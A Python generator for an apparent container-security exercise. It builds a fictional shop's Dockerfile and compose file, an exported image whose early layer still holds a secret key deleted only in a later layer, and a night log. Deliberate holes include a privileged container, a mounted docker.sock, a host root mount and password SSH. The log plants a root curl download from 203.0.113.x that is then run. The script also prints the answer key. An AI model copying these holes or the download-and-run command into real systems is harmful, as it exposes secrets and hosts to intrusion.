"""Invents the shop of Lantern in containers: its Dockerfile, its compose file, an exported image and the record of one night. Prints the answers.
The image has the real shape of "docker save": every piece is a file whose name is its own SHA-256. Its base is only a few empty files."""
import gzip, hashlib, io, json, random, sys, tarfile
from pathlib import Path
shop = Path(sys.argv[1]); home = shop.parent
R = random.SystemRandom()
hexa = lambda n: "".join(R.choice("0123456789abcdef") for _ in range(n))
def write(path, text, mode=0o644): path.parent.mkdir(parents=True, exist_ok=True); path.write_text(text); path.chmod(mode)
flag = f"FLAG{{{hexa(12)}}}"

# ---- the folder of the shop ----
README = """The shop of Lantern

THE PROGRAM
  src/App.java      The website, written for Java 21. It is compiled with:
                        javac -d classes src/App.java
                    It reads /app/prices.csv, and answers at port 8080.
  get-prices.sh     Asks the supplier for the prices. It needs a file with the key, and prints them:
                        ./get-prices.sh FILE > prices.csv
                    This is done once a day, while the image is made. The program never needs the key.
  supplier.key      The key. It is not in this folder: it is only on the computer that makes the image.
  build.sh          The command of every morning. It already gives the key as a secret, with the id "supplier".

WHAT EACH CONTAINER NEEDS
  shop              Port 8080, for everybody. It reads the photos of ./photos and never changes them.
                    It writes only in /tmp. 300 MB of memory and 50 processes are enough.
  db                The database. Only the shop talks to it. It keeps the orders in the volume "orders".
"""
APP = """import com.sun.net.httpserver.HttpServer;
import java.net.InetSocketAddress;
import java.nio.file.*;

/** The website of Lantern: a list of lamps with their prices. */
public class App {
    public static void main(String[] args) throws Exception {
        HttpServer server = HttpServer.create(new InetSocketAddress(8080), 0);
        server.createContext("/", exchange -> {
            byte[] page = Files.readAllBytes(Path.of("/app/prices.csv"));
            exchange.sendResponseHeaders(200, page.length);
            try (var out = exchange.getResponseBody()) { out.write(page); }
        });
        server.start();
    }
}
"""
PRICES = """#!/bin/sh
# Asks the supplier for the prices of today, and prints them. $1 is the file with the key.
[ -f "$1" ] || { echo "I need the file with the key" >&2; exit 1; }
curl -s -H "Authorization: Bearer $(tail -1 "$1")" https://prices.oil-and-wick.example/today.csv
"""
INSTALL = "apt-get update && apt-get install -y vim openssh-server"
DOCKERFILE = f"""# The website of the shop
FROM registry.lantern.example/java:latest
WORKDIR /app
# To repair things quickly, from inside
RUN {INSTALL}
COPY src src
COPY get-prices.sh .
# The key is only for this moment. We delete it in the next line
COPY supplier.key .
RUN ./get-prices.sh supplier.key > prices.csv
RUN rm supplier.key
RUN javac -d classes src/App.java
EXPOSE 8080
CMD ["java", "-cp", "classes", "App"]
"""
COMPOSE = """services:

  shop:
    build: .
    ports:
      - "8080:8080"
    privileged: true          # it did not start, and with this it did
    volumes:
      - ./photos:/app/photos
      - /var/run/docker.sock:/var/run/docker.sock
      - /:/server             # to look at the logs of the computer
    depends_on:
      - db

  db:
    image: registry.lantern.example/postgres:17
    ports:
      - "5432:5432"
    volumes:
      - orders:/var/lib/postgresql/data

volumes:
  orders:
"""
write(shop / "README.txt", README); write(shop / "src/App.java", APP); write(shop / "get-prices.sh", PRICES, 0o755)
write(shop / "build.sh", "#!/bin/sh\ndocker build --secret id=supplier,src=supplier.key -t shop .\n", 0o755)
write(shop / "Dockerfile", DOCKERFILE); write(shop / "compose.yaml", COMPOSE)
for n in ("desk", "floor", "storm"): write(shop / f"photos/{n}.txt", f"(the photo of the {n} lamp)\n")
new, jdk, jre, slim = (hexa(64) for _ in range(4))
rows = [("java:latest", new, "498 MB", "Debian, Java 25 and its compiler"), ("java:25-jdk", new, "498 MB", "Debian, Java 25 and its compiler"),
        ("java:21-jdk", jdk, "471 MB", "Debian, Java 21 and its compiler"), ("java:21-jre", jre, "226 MB", "Debian, Java 21 without the compiler"), ("debian:13-slim", slim, "79 MB", "Debian, without Java")]
write(shop / "images.txt", "The images of registry.lantern.example, this morning\n\n" + "".join(f"{n}\n    sha256:{d}\n    {size}. {what}\n" for n, d, size, what in rows))

# ---- the exported image ----
sha = lambda b: hashlib.sha256(b).hexdigest()
START = 1766556000 + 31536000       # 24 December 2026, 06:00
def layer(files, at):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as t:
        for name, text in files:
            i = tarfile.TarInfo(name); i.mtime = at
            if text is None: i.type, i.mode = tarfile.DIRTYPE, 0o755; t.addfile(i)
            else: data = text.encode(); i.size, i.mode = len(data), 0o755 if "bin/" in name or name.endswith(".sh") else 0o644; t.addfile(i, io.BytesIO(data))
    return out.getvalue()
prices = "lamp;price\n" + "".join(f"{n};{R.randint(9, 60)}\n" for n in ("desk", "floor", "storm", "garden"))
OS = 'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\nID=debian\n'
steps = [("RUN /bin/sh -c #(the small Linux of the base image)", [("bin/", None), ("bin/sh", ""), ("etc/", None), ("etc/os-release", OS), ("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"), ("usr/bin/", None), ("usr/bin/curl", "")]),
         ("RUN /bin/sh -c #(Java, from the base image)", [("opt/java/bin/", None), ("opt/java/bin/java", ""), ("opt/java/bin/javac", "")]),
         ("ENV PATH=/opt/java/bin:/usr/bin:/bin", None),
         ("WORKDIR /app", [("app/", None)]),
         (f"RUN /bin/sh -c {INSTALL} # buildkit", [("usr/bin/vim", ""), ("usr/sbin/sshd", ""), ("etc/ssh/sshd_config", "PasswordAuthentication yes\n")]),
         ("COPY src src # buildkit", [("app/src/", None), ("app/src/App.java", APP)]),
         ("COPY get-prices.sh . # buildkit", [("app/get-prices.sh", PRICES)]),
         ("COPY supplier.key . # buildkit", [("app/supplier.key", f"# Oil and Wick, the supplier. The key of Lantern, to ask for the prices\n{flag}\n")]),
         ("RUN /bin/sh -c ./get-prices.sh supplier.key > prices.csv # buildkit", [("app/prices.csv", prices)]),
         ("RUN /bin/sh -c rm supplier.key # buildkit", [("app/.wh.supplier.key", "")]),
         ("RUN /bin/sh -c javac -d classes src/App.java # buildkit", [("app/classes/", None), ("app/classes/App.class", "(the compiled program)\n")]),
         ("EXPOSE [8080/tcp]", None), ('CMD ["java" "-cp" "classes" "App"]', None)]
blobs, layers, history = {}, [], []
def blob(data): blobs[sha(data)] = data; return sha(data)
stamp = lambda s: f"2026-12-24T06:{s // 60:02}:{s % 60:02}Z"
for n, (line, files) in enumerate(steps):
    history.append({"created": stamp(9 * n), "created_by": line, **({} if files is not None else {"empty_layer": True})})
    if files is not None:
        plain = layer(files, START + 9 * n); packed = gzip.compress(plain, mtime=0); layers.append((blob(packed), len(packed), sha(plain)))
config = json.dumps({"architecture": "amd64", "os": "linux", "created": stamp(9 * len(steps)), "config": {"Env": ["PATH=/opt/java/bin:/usr/bin:/bin"], "WorkingDir": "/app", "Cmd": ["java", "-cp", "classes", "App"], "ExposedPorts": {"8080/tcp": {}}},
                     "history": history, "rootfs": {"type": "layers", "diff_ids": ["sha256:" + d for _, _, d in layers]}}).encode()
OCI = "application/vnd.oci.image."
manifest = json.dumps({"schemaVersion": 2, "mediaType": OCI + "manifest.v1+json", "config": {"mediaType": OCI + "config.v1+json", "digest": "sha256:" + blob(config), "size": len(config)},
                       "layers": [{"mediaType": OCI + "layer.v1.tar+gzip", "digest": "sha256:" + h, "size": size} for h, size, _ in layers]}).encode()
index = {"schemaVersion": 2, "mediaType": OCI + "index.v1+json", "manifests": [{"mediaType": OCI + "manifest.v1+json", "digest": "sha256:" + blob(manifest), "size": len(manifest),
         "annotations": {"io.containerd.image.name": "docker.io/library/shop:latest", "org.opencontainers.image.ref.name": "latest"}}]}
with tarfile.open(home / "shop-image.tar", "w") as t:
    def add(name, data=None):
        i = tarfile.TarInfo(name); i.mtime = START
        if data is None: i.type, i.mode = tarfile.DIRTYPE, 0o755; t.addfile(i)
        else: i.size, i.mode = len(data), 0o644; t.addfile(i, io.BytesIO(data))
    add("blobs/"); add("blobs/sha256/")
    for h in sorted(blobs): add("blobs/sha256/" + h, blobs[h])
    add("index.json", json.dumps(index).encode())
    add("manifest.json", json.dumps([{"Config": "blobs/sha256/" + sha(config), "RepoTags": ["shop:latest"], "Layers": ["blobs/sha256/" + h for h, _, _ in layers]}]).encode())
    add("oci-layout", b'{"imageLayoutVersion":"1.0.0"}')

# ---- what the containers did last night ----
JAVA = "/opt/java/bin/java"
has = {"shop": [JAVA, "/bin/sh", "/usr/bin/curl", "/usr/bin/vim", "/usr/sbin/sshd"], "stock": [JAVA, "/bin/sh"], "invoices": [JAVA, "/bin/sh", "/usr/bin/curl", "/usr/local/bin/make-pdf"],
       "photos": [JAVA, "/bin/sh", "/usr/bin/curl", "/usr/bin/convert"], "mail": ["/usr/sbin/postfix", "/usr/libexec/postfix/smtp", "/bin/sh", "/usr/local/bin/clean-queue"],
       "db": ["/usr/lib/postgresql/17/bin/postgres", "/usr/bin/pg_isready", "/bin/sh"],
       "backup": ["/bin/sh", "/usr/bin/pg_dump", "/bin/tar", "/opt/backup/.bin/send", "/usr/bin/sha256sum"],
       "builder": ["/bin/sh", "/usr/bin/git", "/usr/bin/curl", "/opt/java/bin/javac", "/bin/tar", "/bin/chmod", "/usr/local/bin/semgrep"]}
who = {"shop": "root", "stock": "app", "invoices": "app", "photos": "app", "mail": "root", "db": "postgres", "backup": "root", "builder": "root"}
log = []
def ran(image, minute, program, n=1, second=None):
    log.append((minute, second if second is not None else R.randint(0, 59), f"{image}-{n}", image, who[image], program))
MID = 22 * 60           # the night goes from 22:00 to 06:00
for image, n in [("stock", 1), ("invoices", 1), ("photos", 1), ("shop", 1), ("shop", 2)]: ran(image, MID + R.randint(0, 6), f"{JAVA} -cp classes App", n)
bad_day = R.choice(["stock", "invoices", "photos"])
at = MID + R.randint(60, 200)
for i in range(R.randint(9, 14)): ran(bad_day, at + 2 * i, f"{JAVA} -cp classes App")     # it falls and starts again: ugly, but its image explains it
for m in range(MID, MID + 480, 10): ran("db", m, "/usr/bin/pg_isready -q", second=0)
for m in range(MID, MID + 480, 30): ran("mail", m + R.randint(0, 9), "/usr/libexec/postfix/smtp -t unix"); ran("mail", m + 9, "/bin/sh -c clean-queue", second=1); ran("mail", m + 9, "/usr/local/bin/clean-queue", second=2)
for m in sorted(R.sample(range(MID, MID + 480), 14)): ran("invoices", m, "/usr/local/bin/make-pdf"); ran("photos", m + 1, "/usr/bin/convert -resize 800 in.jpg out.jpg")
three = MID + 300
for i, p in enumerate(["/bin/sh /opt/backup/run.sh", "/usr/bin/pg_dump -h db orders", "/bin/tar -czf /tmp/orders.tar.gz /tmp/orders.sql", "/usr/bin/sha256sum /tmp/orders.tar.gz", "/opt/backup/.bin/send /tmp/orders.tar.gz"]): ran("backup", three + i, p, second=4 * i)
two = MID + R.randint(200, 260)
for i, p in enumerate(["/bin/sh -c ./build.sh", "/usr/bin/git clone https://git.lantern.example/shop", "/usr/bin/curl -s -o /tmp/tools.tar https://git.lantern.example/tools.tar", "/bin/tar -xf /tmp/tools.tar", "/bin/chmod +x check.sh", "/usr/local/bin/semgrep scan src", "/opt/java/bin/javac -d classes src/App.java"]): ran("builder", two + i // 3, p, second=7 * i % 60)
# The only one that runs as root and has a curl that it does not need: what the rest of the room repairs would have stopped it.
copy = R.choice([1, 2])
folder, name = R.choice(["/usr/local/bin", "/usr/local/sbin", "/opt/java/bin", "/usr/bin"]), R.choice(["java-update", "font-cache", "time-sync", "log-rotate", "disk-check"])
program = f"{folder}/{name}"; server = f"203.0.113.{R.randint(20, 240)}"
night = MID + R.randint(262, 292)
ran("shop", night, f"/bin/sh -c curl -s -o {program} http://{server}/{name}", copy, 11); ran("shop", night, f"/usr/bin/curl -s -o {program} http://{server}/{name}", copy, 11)
for i in range(R.randint(3, 6)): ran("shop", night + 1 + 40 * i, program, copy, 0)
log.sort(key=lambda x: (x[0], x[1]))
night_file = "".join(f"2026-12-{23 if m < 1440 else 24}T{m % 1440 // 60:02}:{m % 60:02}:{s:02}Z {c} {i} {u} {p}\n" for m, s, c, i, u, p in log)
write(home / "night/last-night.log", night_file)
write(home / "night/programs.txt", "".join(f"{i} {p}\n" for i in sorted(has) for p in sorted(has[i])))
print(f"secret={flag}\nodd={program}")
